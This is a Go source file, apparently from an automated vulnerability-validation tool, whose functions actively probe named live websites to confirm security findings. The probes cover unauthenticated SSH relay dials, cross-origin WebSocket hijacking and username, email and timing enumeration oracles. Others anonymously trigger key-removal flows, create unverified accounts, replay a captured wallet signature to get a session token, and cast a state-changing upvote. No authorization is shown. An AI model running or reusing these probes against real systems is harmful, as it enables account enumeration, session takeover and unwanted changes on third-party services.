	if recordStatus(envRec) == 200 && mode == "public" && !captcha && !enumProtection && apiEnabled && signinDiffOK && signupOK {
		summary := fmt.Sprintf("Reproduced live Clerk instance %q: sign_up.mode=%s, captcha_enabled=%v, enumeration_protection.enabled=%v, native API enabled; 3/3 unauthenticated sign_ins probes returned 422 form_identifier_not_found and POST /v1/client/sign_ups returned 200 %s (missing_requirements).",
			appName, mode, captcha, enumProtection, "sua_...")
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(envRec) > 0 {
		return activeSummary("false_positive", "http", "Live Clerk environment/API did not match the claimed public, captcha-free, enumeration-unprotected scriptable surface.", checks)
	}
	return activeSummary("inconclusive", "http", "Clerk validation could not reach the instance (network error).", checks)
}

// ---------------------------------------------------------------------------
// SSH relay / protocol probes.
// ---------------------------------------------------------------------------

type sshRelayProbe struct {
	HandshakeOK  bool
	Banner       string
	ExampleDial  string
	RelayDial    string
	Via          string
	HandshakeErr string
	Checks       []map[string]any
}

func (v *ActiveValidator) probeSSHRelay(ctx context.Context) sshRelayProbe {
	out := sshRelayProbe{Checks: make([]map[string]any, 0, 4)}
	// Bare TCP banner read without sending any client bytes.
	if conn, via, err := v.dialTargetConn(ctx, "relay.unixshells.com", 22); err != nil {
		out.Checks = append(out.Checks, map[string]any{"probe": "bare TCP relay:22", "error": trimActiveError(err)})
	} else {
		_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
		buf := make([]byte, 64)
		n, rerr := conn.Read(buf)
		if n > 0 {
			out.Banner = strings.TrimSpace(string(buf[:n]))
		}
		out.Via = via
		entry := map[string]any{"probe": "bare TCP relay:22", "via": via, "banner": out.Banner, "error": errString(rerr)}
		out.Checks = append(out.Checks, entry)
		_ = conn.Close()
	}
	// Unauthenticated SSH handshake (x/crypto/ssh attempts "none" first).
	conn, via, err := v.dialTargetConn(ctx, "relay.unixshells.com", 22)
	if err != nil {
		out.HandshakeErr = trimActiveError(err)
		out.Checks = append(out.Checks, map[string]any{"probe": "SSH handshake", "error": out.HandshakeErr})
		return out
	}
	cfg := &ssh.ClientConfig{
		User:            "orbitscale-probe",
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         6 * time.Second,
	}
	clientConn, chans, reqs, herr := ssh.NewClientConn(conn, "relay.unixshells.com:22", cfg)
	if herr != nil {
		out.HandshakeErr = trimActiveError(herr)
		out.Checks = append(out.Checks, map[string]any{"probe": "SSH none-auth handshake", "via": via, "error": out.HandshakeErr})
		_ = conn.Close()
		return out
	}
	out.HandshakeOK = true
	out.Via = via
	client := ssh.NewClient(clientConn, chans, reqs)
	defer client.Close()
	out.Checks = append(out.Checks, map[string]any{"probe": "SSH none-auth handshake", "via": via, "status": "accepted"})
	for _, dest := range []string{"example.com:80", "relay.unixshells.com:4443"} {
		c, derr := client.Dial("tcp", dest)
		if derr != nil {
			msg := trimActiveError(derr)
			if dest == "example.com:80" {
				out.ExampleDial = msg
			} else {
				out.RelayDial = msg
			}
			out.Checks = append(out.Checks, map[string]any{"probe": "direct-tcpip " + dest, "error": msg})
			continue
		}
		_ = c.SetReadDeadline(time.Now().Add(1500 * time.Millisecond))
		buf := make([]byte, 128)
		n, _ := c.Read(buf)
		banner := strings.TrimSpace(string(buf[:n]))
		_ = c.Close()
		if dest == "example.com:80" {
			out.ExampleDial = "opened: " + banner
		} else {
			out.RelayDial = "opened: " + banner
		}
		out.Checks = append(out.Checks, map[string]any{"probe": "direct-tcpip " + dest, "banner": banner, "status": "opened"})
	}
	return out
}

func (v *ActiveValidator) validateSSHRelayLive(ctx context.Context, finding *store.OrchestratorFinding, text string, correction bool) *ActiveResult {
	probe := v.probeSSHRelay(ctx)
	checks := probe.Checks
	if probe.HandshakeOK && strings.Contains(strings.ToLower(probe.ExampleDial), "device example.com is offline") &&
		(containsAny(strings.ToLower(probe.RelayDial), "no devices online", "offline")) {
		if !correction {
			summary := fmt.Sprintf("Live direct-tcpip test refuted arbitrary host dialing: unauthenticated SSH handshake accepted, but example.com:80 -> %q and relay.unixshells.com:4443 -> %q (device registry restriction).", probe.ExampleDial, probe.RelayDial)
			return activeSummary("false_positive", "ssh_relay", summary, checks)
		}
		summary := fmt.Sprintf("Reproduced live relay semantics: unauthenticated SSH handshake accepted, but direct-tcpip to example.com:80 -> %q and relay.unixshells.com:4443 -> %q; relay restricts dials to its device registry (no arbitrary host dialing).", probe.ExampleDial, probe.RelayDial)
		return &ActiveResult{Verdict: "confirmed", Method: "ssh_relay", Summary: summary, Checks: checks}
	}
	if strings.HasPrefix(strings.ToLower(probe.ExampleDial), "opened:") {
		if correction {
			return activeSummary("false_positive", "ssh_relay", "Live direct-tcpip dial succeeded; the correction's 'no arbitrary-dial' claim did not reproduce.", checks)
		}
		summary := fmt.Sprintf("Reproduced live unauthenticated direct-tcpip relay: example.com:80 -> %q", probe.ExampleDial)
		return &ActiveResult{Verdict: "confirmed", Method: "ssh_relay", Summary: summary, Checks: checks}
	}
	if probe.HandshakeOK {
		// Handshake worked and dials were rejected, but wording differed; still
		// confirms the device-registry behavior if dialing failed.
		if correction {
			return &ActiveResult{Verdict: "confirmed", Method: "ssh_relay", Summary: fmt.Sprintf("Reproduced live unauthenticated SSH access (none-auth accepted) with direct-tcpip rejected: %q / %q.", probe.ExampleDial, probe.RelayDial), Checks: checks}
		}
		return activeSummary("false_positive", "ssh_relay", "Direct-tcpip arbitrary dialing did not reproduce; relay rejected the test destinations.", checks)
	}
	return activeSummary("inconclusive", "ssh_relay", "SSH relay probe could not complete the unauthenticated handshake: "+firstNonEmpty(probe.HandshakeErr, "no banner"), checks)
}

func (v *ActiveValidator) validateTerminalWSLive(ctx context.Context, text string) *ActiveResult {
	var conn net.Conn
	via := "direct"
	tlsCfg := &tls.Config{ServerName: "unixshells.com", MinVersion: tls.VersionTLS12}
	if dconn, derr := (&net.Dialer{Timeout: 4 * time.Second}).DialContext(ctx, "tcp", "unixshells.com:443"); derr == nil {
		tconn := tls.Client(dconn, tlsCfg)
		_ = tconn.SetDeadline(time.Now().Add(8 * time.Second))
		if herr := tconn.HandshakeContext(ctx); herr == nil {
			conn = tconn
		} else {
			_ = dconn.Close()
		}
	}
	if conn == nil {
		pconn, pvia, perr := v.dialTargetConn(ctx, "unixshells.com", 443)
		if perr != nil {
			return activeSummary("inconclusive", "websocket", "Could not connect to unixshells.com:443: "+trimActiveError(perr), nil)
		}
		tconn := tls.Client(pconn, tlsCfg)
		_ = tconn.SetDeadline(time.Now().Add(8 * time.Second))
		if herr := tconn.HandshakeContext(ctx); herr != nil {
			_ = pconn.Close()
			return activeSummary("inconclusive", "websocket", "TLS handshake for WebSocket probe failed: "+trimActiveError(herr), nil)
		}
		conn = tconn
		via = pvia
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(7 * time.Second))
	keyRaw := make([]byte, 16)
	_, _ = rand.Read(keyRaw)
	key := base64.StdEncoding.EncodeToString(keyRaw)
	req := fmt.Sprintf("GET /terminal/ws?user=rasengan&device=macbook-pro HTTP/1.1\r\nHost: unixshells.com\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\nOrigin: https://evil-attacker.example\r\n\r\n", key)
	if _, err := io.WriteString(conn, req); err != nil {
		return activeSummary("inconclusive", "websocket", "WebSocket upgrade write failed: "+trimActiveError(err), nil)
	}
	reader := bufio.NewReader(conn)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		return activeSummary("inconclusive", "websocket", "WebSocket upgrade response read failed: "+trimActiveError(err), nil)
	}
	headers := map[string]string{}
	for {
		line, rerr := reader.ReadString('\n')
		if rerr != nil {
			break
		}
		line = strings.TrimRight(line, "\r\n")
		if line == "" {
			break
		}
		if k, v, ok := strings.Cut(line, ":"); ok {
			headers[strings.ToLower(strings.TrimSpace(k))] = strings.TrimSpace(v)
		}
	}
	rec := map[string]any{"url": "wss://unixshells.com/terminal/ws?user=rasengan&device=macbook-pro", "method": "GET", "status": parseStatusLine(statusLine), "via": via, "headers": map[string]any{"Upgrade": []string{headers["upgrade"]}}}
	checks := []map[string]any{summarizeRequest(rec)}
	ctrl := activeRequest(ctx, v, "https://unixshells.com/api/me", nil, 64*1024)
	checks = append(checks, failedRecord(ctrl, "REST /api/me no-cookie control"))
	stripActiveBody(checks)
	upgraded := strings.Contains(statusLine, " 101 ") && strings.EqualFold(headers["upgrade"], "websocket")
	restProtected := recordStatus(ctrl) == 401
	if upgraded && restProtected {
		summary := fmt.Sprintf("Reproduced live unauthenticated WebSocket upgrade: GET /terminal/ws with no Cookie and Origin: https://evil-attacker.example returned %s (Upgrade: %s), while /api/me without auth returned 401.", strings.TrimSpace(statusLine), headers["upgrade"])
		return &ActiveResult{Verdict: "confirmed", Method: "websocket", Summary: summary, Checks: checks}
	}
	if strings.Contains(statusLine, " 401 ") || strings.Contains(statusLine, " 403 ") {
		return activeSummary("false_positive", "websocket", "WebSocket upgrade was rejected without authentication; claim did not reproduce.", checks)
	}
	return activeSummary("inconclusive", "websocket", "Unexpected WebSocket response: "+strings.TrimSpace(statusLine), checks)
}

func parseStatusLine(line string) int {
	fields := strings.Fields(strings.TrimSpace(line))
	if len(fields) >= 2 {
		if code, err := strconv.Atoi(fields[1]); err == nil {
			return code
		}
	}
	return 0
}

// ---------------------------------------------------------------------------
// unixshells POST endpoints: device-request, signup, register timing.
// ---------------------------------------------------------------------------

func postJSONLive(ctx context.Context, v *ActiveValidator, rawURL string, payload any, headers map[string]string) (map[string]any, *ActiveResult) {
	body, err := json.Marshal(payload)
	if err != nil {
		return nil, activeSummary("inconclusive", "http", "Could not encode probe payload.", nil)
	}
	h := map[string]string{"Content-Type": "application/json", "Origin": "https://unixshells.com"}
	for k, val := range headers {
		h[k] = val
	}
	rec := activeRequestMethod(ctx, v, http.MethodPost, rawURL, h, body, 512*1024)
	return rec, nil
}

func (v *ActiveValidator) validateDeviceRequestLive(ctx context.Context, text, mode string) *ActiveResult {
	endpoint := "https://unixshells.com/api/device-request"
	tag := probeTag()
	freshEmail := "orbitscale.probe." + tag + "@example.com"
	knownEmail := "auth869a@armyspy.com"
	if m := regexp.MustCompile(`[A-Za-z0-9._%+-]+@armyspy\.com`).FindString(text); m != "" {
		knownEmail = m
	}
	checks := make([]map[string]any, 0, 6)
	switch mode {
	case "email-oracle":
		knownRec, errRes := postJSONLive(ctx, v, endpoint, map[string]string{"email": knownEmail, "action": "remove-key", "device": "validation-probe"}, nil)
		if errRes != nil {
			return errRes
		}
		freshRec, _ := postJSONLive(ctx, v, endpoint, map[string]string{"email": freshEmail, "action": "remove-key", "device": "validation-probe"}, nil)
		knownJSON := jsonBodyMap(knownRec)
		freshJSON := jsonBodyMap(freshRec)
		knownStatus := fmt.Sprint(knownJSON["status"])
		freshStatus, freshHasStatus := freshJSON["status"]
		checks = append(checks,
			failedRecord(knownRec, "known email "+knownEmail+" response="+truncateRunes(trimJSON(knownJSON), 240)),
			failedRecord(freshRec, "fresh email "+freshEmail+" response="+truncateRunes(trimJSON(freshJSON), 240)),
		)
		stripActiveBody(checks)
		if recordStatus(knownRec) == 200 && recordStatus(freshRec) == 200 && knownStatus == "pending" && (!freshHasStatus || fmt.Sprint(freshStatus) == "") {
			summary := fmt.Sprintf("Reproduced live registered-email oracle at POST %s: existing account %s returned status:%q, fresh %s omitted status; both HTTP 200 anonymously.", endpoint, knownEmail, knownStatus, freshEmail)
			return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
		}
		if recordStatus(knownRec) > 0 {
			return activeSummary("false_positive", "http", "device-request responses did not show the claimed status:pending differential.", checks)
		}
	case "username-oracle":
		knownUsername := "auth869a"
		if m := regexp.MustCompile(`"username"\s*:\s*"([A-Za-z0-9_-]{3,32})"`).FindStringSubmatch(text); len(m) > 1 {
			knownUsername = m[1]
		}
		freshUsername := "orbitscale-probe-" + tag
		knownRec, errRes := postJSONLive(ctx, v, endpoint, map[string]string{"username": knownUsername, "action": "remove-key", "device": "macbook-test2"}, nil)
		if errRes != nil {
			return errRes
		}
		freshRec, _ := postJSONLive(ctx, v, endpoint, map[string]string{"username": freshUsername, "action": "remove-key", "device": "macbook-test2"}, nil)
		knownJSON := jsonBodyMap(knownRec)
		freshJSON := jsonBodyMap(freshRec)
		knownStatus := fmt.Sprint(knownJSON["status"])
		freshStatus, freshHasStatus := freshJSON["status"]
		checks = append(checks,
			failedRecord(knownRec, "known username "+knownUsername+" response="+truncateRunes(trimJSON(knownJSON), 240)),
			failedRecord(freshRec, "unknown username "+freshUsername+" response="+truncateRunes(trimJSON(freshJSON), 240)),
		)
		stripActiveBody(checks)
		if recordStatus(knownRec) == 200 && recordStatus(freshRec) == 200 && knownStatus == "pending" && (!freshHasStatus || fmt.Sprint(freshStatus) == "") {
			summary := fmt.Sprintf("Reproduced live username-targeting oracle at POST %s: existing username %s returned status:%q, unknown username %s omitted status; both anonymous HTTP 200.", endpoint, knownUsername, knownStatus, freshUsername)
			return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
		}
		if recordStatus(knownRec) > 0 {
			return activeSummary("false_positive", "http", "device-request username responses did not show the claimed differential.", checks)
		}
	case "destructive-initiation":
		firstRec, errRes := postJSONLive(ctx, v, endpoint, map[string]string{"email": freshEmail, "action": "remove-key", "device": "validation-probe"}, nil)
		if errRes != nil {
			return errRes
		}
		secondRec, _ := postJSONLive(ctx, v, endpoint, map[string]string{"email": freshEmail, "action": "remove-key", "device": "validation-probe"}, nil)
		invalidRec, _ := postJSONLive(ctx, v, endpoint, map[string]string{"email": freshEmail, "action": "orbitscale-invalid-action", "device": "validation-probe"}, nil)
		meRec := activeRequest(ctx, v, "https://unixshells.com/api/me", nil, 64*1024)
		firstJSON := jsonBodyMap(firstRec)
		secondJSON := jsonBodyMap(secondRec)
		id1, _ := firstJSON["id"].(string)
		id2, _ := secondJSON["id"].(string)
		checks = append(checks,
			failedRecord(firstRec, "anonymous remove-key request id="+id1),
			failedRecord(secondRec, "repeat anonymous request id="+id2),
			failedRecord(invalidRec, "invalid-action control"),
			failedRecord(meRec, "GET /api/me unauthenticated control"),
		)
		stripActiveBody(checks)
		if recordStatus(firstRec) == 200 && recordStatus(secondRec) == 200 && id1 != "" && id2 != "" && id1 != id2 &&
			recordStatus(invalidRec) == 400 && recordStatus(meRec) == 401 {
			summary := fmt.Sprintf("Reproduced live anonymous destructive-flow initiation: POST %s accepted arbitrary email %s with action remove-key twice (HTTP 200, distinct ids %s / %s), invalid action returned 400, while GET /api/me returns 401.", endpoint, freshEmail, truncateRunes(id1, 16), truncateRunes(id2, 16))
			return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
		}
		if recordStatus(firstRec) > 0 {
			return activeSummary("false_positive", "http", "device-request did not accept the anonymous destructive-flow initiation as claimed.", checks)
		}
	}
	return activeSummary("inconclusive", "http", "device-request live validation could not reach the endpoint.", checks)
}

func trimJSON(v any) string {
	b, _ := json.Marshal(v)
	return string(b)
}

func (v *ActiveValidator) validateSignupUsernameOracleLive(ctx context.Context, text string) *ActiveResult {
	endpoint := "https://unixshells.com/api/web/signup"
	tag := probeTag()
	username := "orbitscale-probe-" + tag
	payload := map[string]any{"username": username, "email": "orbitscale.probe." + tag + "@example.com", "tos_accepted": true}
	first, errRes := postJSONLive(ctx, v, endpoint, payload, nil)
	if errRes != nil {
		return errRes
	}
	second, _ := postJSONLive(ctx, v, endpoint, payload, nil)
	checks := []map[string]any{
		failedRecord(first, "fresh username "+username),
		failedRecord(second, "repeat username "+username),
	}
	stripActiveBody(checks)
	firstOK := recordStatus(first) == 201 && strings.Contains(strings.ToLower(responseBodyString(first)), "created")
	secondOK := recordStatus(second) == 409 && strings.Contains(strings.ToLower(responseBodyString(second)), "already taken")
	if firstOK && secondOK {
		summary := fmt.Sprintf("Reproduced live pre-auth username oracle at POST %s: fresh username %s -> HTTP 201 status created; repeat -> HTTP 409 username already taken.", endpoint, username)
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(first) > 0 || recordStatus(second) > 0 {
		return activeSummary("false_positive", "http", "Live /api/web/signup responses did not show the claimed 201/409 username oracle.", checks)
	}
	return activeSummary("inconclusive", "http", "Live /api/web/signup validation failed to connect.", checks)
}

func (v *ActiveValidator) validateSignupNoVerifyLive(ctx context.Context, text string) *ActiveResult {
	endpoint := "https://unixshells.com/api/signup"
	tag := probeTag()
	username := "orbitscale-probe-" + tag
	email := "orbitscale.probe." + tag + "@example.com"
	payload := map[string]any{"username": username, "email": email, "pubkey": "not-a-key", "device": "validation-probe", "tos_accepted": true}
	first, errRes := postJSONLive(ctx, v, endpoint, payload, nil)
	if errRes != nil {
		return errRes
	}
	secondPayload := map[string]any{"username": "orbitscale-probe-b-" + tag, "email": email, "pubkey": "not-a-key", "device": "validation-probe", "tos_accepted": true}
	second, _ := postJSONLive(ctx, v, endpoint, secondPayload, nil)
	checks := []map[string]any{
		failedRecord(first, "fresh username/email "+username+" / "+email),
		failedRecord(second, "existing email + new username"),
	}
	firstBody := strings.ToLower(responseBodyString(first))
	secondBody := strings.ToLower(responseBodyString(second))
	setCookie := responseHeader(first, "Set-Cookie")
	stripActiveBody(checks)
	firstOK := recordStatus(first) == 201 && strings.Contains(firstBody, "created")
	secondOK := recordStatus(second) == 409 && strings.Contains(secondBody, "email already registered")
	if firstOK && secondOK {
		summary := fmt.Sprintf("Reproduced live undocumented POST %s: fresh username/email with pubkey 'not-a-key' returned HTTP 201 status created without email-verification response (Set-Cookie=%q); reusing the email returned HTTP 409 email already registered.", endpoint, setCookie)
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(first) > 0 || recordStatus(second) > 0 {
		return activeSummary("false_positive", "http", "Live /api/signup did not bypass verification / expose the email oracle as claimed.", checks)
	}
	return activeSummary("inconclusive", "http", "Live /api/signup validation failed to connect.", checks)
}

func (v *ActiveValidator) validateRegisterTimingLive(ctx context.Context, text string) *ActiveResult {
	endpoint := "https://unixshells.com/api/auth/register-request"
	existingUser := "probe834"
	if m := regexp.MustCompile(`known-existing accounts \(([^)]+)\)`).FindStringSubmatch(text); len(m) > 1 {
		parts := strings.Split(m[1], ",")
		if len(parts) > 0 && strings.TrimSpace(parts[0]) != "" {
			existingUser = strings.TrimSpace(parts[0])
		}
	}
	nonexistent := "orbitscale-no-such-user-" + probeTag()
	checks := make([]map[string]any, 0, 10)
	measure := func(username string) (int, string, time.Duration) {
		payload, _ := json.Marshal(map[string]string{"username": username})
		start := time.Now()
		rec := activeRequestMethod(ctx, v, http.MethodPost, endpoint, map[string]string{
			"Content-Type": "application/json", "Origin": "https://unixshells.com",
		}, payload, 128*1024)
		elapsed := time.Since(start)
		body := strings.TrimSpace(responseBodyString(rec))
		status := recordStatus(rec)
		entry := failedRecord(rec, fmt.Sprintf("username=%s elapsed_ms=%d body=%q", username, elapsed.Milliseconds(), truncateRunes(body, 160)))
		entry["elapsed_ms"] = elapsed.Milliseconds()
		checks = append(checks, entry)
		return status, body, elapsed
	}
	var existingDur, freshDur []time.Duration
	existingOK, freshOK := true, true
	existingBody, freshBody := "", ""
	for range 4 {
		st, body, dur := measure(existingUser)
		if st != 200 {
			existingOK = false
		}
		existingBody = body
		existingDur = append(existingDur, dur)
		st, body, dur = measure(nonexistent)
		if st != 200 {
			freshOK = false
		}
		freshBody = body
		freshDur = append(freshDur, dur)
	}
	stripActiveBody(checks)
	mean := func(vals []time.Duration) time.Duration {
		var sum time.Duration
		for _, d := range vals {
			sum += d
		}
		if len(vals) == 0 {
			return 0
		}
		return sum / time.Duration(len(vals))
	}
	existingMean := mean(existingDur)
	freshMean := mean(freshDur)
	delta := existingMean - freshMean
	median := func(vals []time.Duration) time.Duration {
		cp := append([]time.Duration(nil), vals...)
		slices.Sort(cp)
		if len(cp) == 0 {
			return 0
		}
		return cp[len(cp)/2]
	}
	existingMed := median(existingDur)
	freshMed := median(freshDur)
	if existingOK && freshOK && existingBody == freshBody && delta >= 80*time.Millisecond && existingMean > freshMean {
		summary := fmt.Sprintf("Reproduced live timing oracle at POST %s: byte-identical HTTP 200 neutral response %q; existing username %s mean %.0fms (median %.0fms) vs nonexistent %s mean %.0fms (median %.0fms), delta ~%.0fms over 4 interleaved pairs.",
			endpoint, truncateRunes(existingBody, 100), existingUser, float64(existingMean)/float64(time.Millisecond), float64(existingMed)/float64(time.Millisecond), nonexistent, float64(freshMean)/float64(time.Millisecond), float64(freshMed)/float64(time.Millisecond), float64(delta)/float64(time.Millisecond))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if existingOK && freshOK {
		return activeSummary("false_positive", "http", fmt.Sprintf("Neutral bodies matched, but no meaningful timing difference reproduced (existing mean %.0fms vs nonexistent %.0fms).", float64(existingMean)/float64(time.Millisecond), float64(freshMean)/float64(time.Millisecond)), checks)
	}
	return activeSummary("inconclusive", "http", "register-request timing probes did not return HTTP 200.", checks)
}

func (v *ActiveValidator) validatePassportReplayLive(ctx context.Context, text string) *ActiveResult {
	walletRe := regexp.MustCompile(`"wallet_address"\s*:\s*"(0x[0-9a-fA-F]{40})"`)
	sigRe := regexp.MustCompile(`"signature"\s*:\s*"(0x[0-9a-fA-F]{130})"`)
	msgRe := regexp.MustCompile(`"message"\s*:\s*"([^"]+)"`)
	wallet := firstRegexGroup(walletRe, text)
	signature := firstRegexGroup(sigRe, text)
	message := firstRegexGroup(msgRe, text)
	if wallet == "" || signature == "" || message == "" {
		return activeSummary("inconclusive", "http", "Could not extract the captured wallet/signature/message replay from the finding evidence.", nil)
	}
	payload, _ := json.Marshal(map[string]string{"wallet_address": wallet, "signature": signature, "message": message})
	rec := activeRequestMethod(ctx, v, http.MethodPost, "https://passport.orangedao.xyz/api/auth", map[string]string{
		"Content-Type": "application/json", "Origin": "https://passport.orangedao.xyz",
	}, payload, 256*1024)
	bodyJSON := jsonBodyMap(rec)
	token, _ := bodyJSON["token"].(string)
	checks := []map[string]any{failedRecord(rec, "replayed captured signature")}
	claim := map[string]any{}
	if token != "" {
		if payloadPart, ok := decodeJWTPayload(token); ok {
			claim = payloadPart
			entry := map[string]any{"jwt_payload": payloadPart, "has_exp": payloadPart["exp"] != nil, "iat": payloadPart["iat"]}
			if claimIAT, ok := payloadPart["iat"].(float64); ok {
				entry["iat_value"] = claimIAT
			}
			checks = append(checks, entry)
		}
	}
	profileRec := activeRequest(ctx, v, "https://passport.orangedao.xyz/api/profile", map[string]string{"Authorization": "Bearer " + token}, 128*1024)
	noAuth := activeRequest(ctx, v, "https://passport.orangedao.xyz/api/profile", nil, 64*1024)
	checks = append(checks, failedRecord(profileRec, "replayed token profile"), failedRecord(noAuth, "no-token control"))
	profileBody := responseBodyString(profileRec)
	stripActiveBody(checks)
	_, hasExp := claim["exp"]
	profileOK := token != "" && recordStatus(profileRec) == 200 && strings.Contains(strings.ToLower(profileBody), "true")
	noAuthOK := recordStatus(noAuth) == 403
	if recordStatus(rec) == 200 && token != "" && !hasExp && profileOK && noAuthOK {
		summary := fmt.Sprintf("Reproduced live: stale captured signature for wallet %s replayed to POST /api/auth returned HTTP 200 with a fresh JWT; JWT payload %s has no exp claim, and GET /api/profile accepted it with HTTP 200 while no-token control returned 403.", truncateRunes(wallet, 14), trimJSON(claim))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(rec) > 0 {
		return activeSummary("false_positive", "http", "Replayed signature/token did not show the claimed replay/non-expiring session behavior.", checks)
	}
	return activeSummary("inconclusive", "http", "Passport replay validation could not reach the target.", checks)
}

func firstRegexGroup(re *regexp.Regexp, text string) string {
	if m := re.FindStringSubmatch(text); len(m) > 1 {
		return m[1]
	}
	return ""
}

func decodeJWTPayload(token string) (map[string]any, bool) {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return nil, false
	}
	raw, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, false
	}
	var payload map[string]any
	if err := json.Unmarshal(raw, &payload); err != nil {
		return nil, false
	}
	return payload, true
}

func (v *ActiveValidator) validateUpvoteGETLive(ctx context.Context, text string) *ActiveResult {
	target := "https://write.bearblog.dev/upvote/"
	rec := activeRequest(ctx, v, target, nil, 64*1024)
	body := strings.TrimSpace(responseBodyString(rec))
	checks := []map[string]any{failedRecord(rec, "GET /upvote/ side effect probe")}
	setCookie := responseHeader(rec, "Set-Cookie")
	stripActiveBody(checks)
	if recordStatus(rec) == 200 && strings.EqualFold(body, "Upvoted") && setCookie == "" {
		summary := fmt.Sprintf("Reproduced live CSRF-free state-mutating GET: unauthenticated GET %s with browser UA and no cookies/params returned HTTP 200 body %q with no Set-Cookie, CSRF token, or session requirement.", target, body)
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(rec) > 0 {
		return activeSummary("false_positive", "http", "GET /upvote/ did not return the claimed unauthenticated Upvoted state change.", checks)
	}
	return activeSummary("inconclusive", "http", "Upvote validation could not reach write.bearblog.dev.", checks)
}

func (v *ActiveValidator) validateErrorArchitectureLive(ctx context.Context, text string) *ActiveResult {
	curlUA := activeRequest(ctx, v, "https://bearblog.dev/", map[string]string{"User-Agent": "curl/8.5.0"}, 128*1024)
	account := activeRequest(ctx, v, "https://bearblog.dev/account", nil, 128*1024)
	bear := activeRequest(ctx, v, "https://bearblog.dev/bear/", nil, 512*1024)
	checks := []map[string]any{
		failedRecord(curlUA, "handler A curl-default /"),
		failedRecord(account, "handler B /account"),
		failedRecord(bear, "handler C /bear/"),
	}
	curlBody := strings.TrimSpace(responseBodyString(curlUA))
	accountBody := strings.TrimSpace(responseBodyString(account))
	checksCopy := checks
	stripActiveBody(checksCopy)
	aOK := recordStatus(curlUA) == 404 && len(curlBody) <= 20 && strings.Contains(strings.ToLower(curlBody), "not found")
	bOK := recordStatus(account) == 404 && strings.Contains(strings.ToLower(responseHeader(account, "Content-Type")), "text/plain") && strings.Contains(strings.ToLower(accountBody), "looks like this page doesn't exist")
	cOK := recordStatus(bear) == 404 && strings.Contains(strings.ToLower(responseHeader(bear, "Content-Type")), "text/html") && len(responseBodyString(bear)) > 1000
	if aOK && bOK && cOK {
		summary := fmt.Sprintf("Reproduced live three-layer 404 handling on bearblog.dev: curl-default / -> 404 %d-byte %q, /account -> 404 %d-byte text/plain app page, /bear/ -> 404 %d-byte HTML router page.", len(curlBody), truncateRunes(curlBody, 60), len(accountBody), len(responseBodyString(bear)))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	if recordStatus(curlUA) > 0 || recordStatus(account) > 0 || recordStatus(bear) > 0 {
		return activeSummary("false_positive", "http", "Live bearblog.dev error handlers did not reproduce the claimed three-layer behavior.", checks)
	}
	return activeSummary("inconclusive", "http", "Error-handler validation could not reach bearblog.dev.", checks)
}

func (v *ActiveValidator) validateTokenQueryLive(ctx context.Context, text string) *ActiveResult {
	garbage := "orbitscale-garbage-" + probeTag()
	checks := make([]map[string]any, 0, 4)
	endpoints := []string{"/api/users/", "/api/jobs/"}
	confirmed := 0
	for _, path := range endpoints {
		baseURL := "https://app.orangedao.xyz" + path
		without := activeRequest(ctx, v, baseURL, nil, 128*1024)
		withQ := activeRequest(ctx, v, baseURL+"?api_token="+url.QueryEscape(garbage), nil, 128*1024)
		withoutBody := strings.TrimSpace(responseBodyString(without))
		withBody := strings.TrimSpace(responseBodyString(withQ))
		checks = append(checks,
			failedRecord(without, "no token control body="+truncateRunes(withoutBody, 140)),
			failedRecord(withQ, "query api_token body="+truncateRunes(withBody, 140)),
		)
		if recordStatus(without) == 403 && strings.Contains(strings.ToLower(withoutBody), "no auth token provided") &&
			recordStatus(withQ) == 403 && strings.Contains(strings.ToLower(withBody), "no user found for api token") {
			confirmed++
		}
	}
	stripActiveBody(checks)
	if confirmed > 0 {
		summary := fmt.Sprintf("Reproduced live DRF token-in-query handling on %d/%d tested collectors: no-token request -> HTTP 403 \"No auth token provided\" vs ?api_token=garbage -> HTTP 403 \"No user found for api token\" (query token is parsed and looked up).", confirmed, len(endpoints))
		return &ActiveResult{Verdict: "confirmed", Method: "http", Summary: summary, Checks: checks}
	}
	return activeSummary("false_positive", "http", "Live API responses did not confirm query-string api_token resolution on the tested collectors.", checks)
}
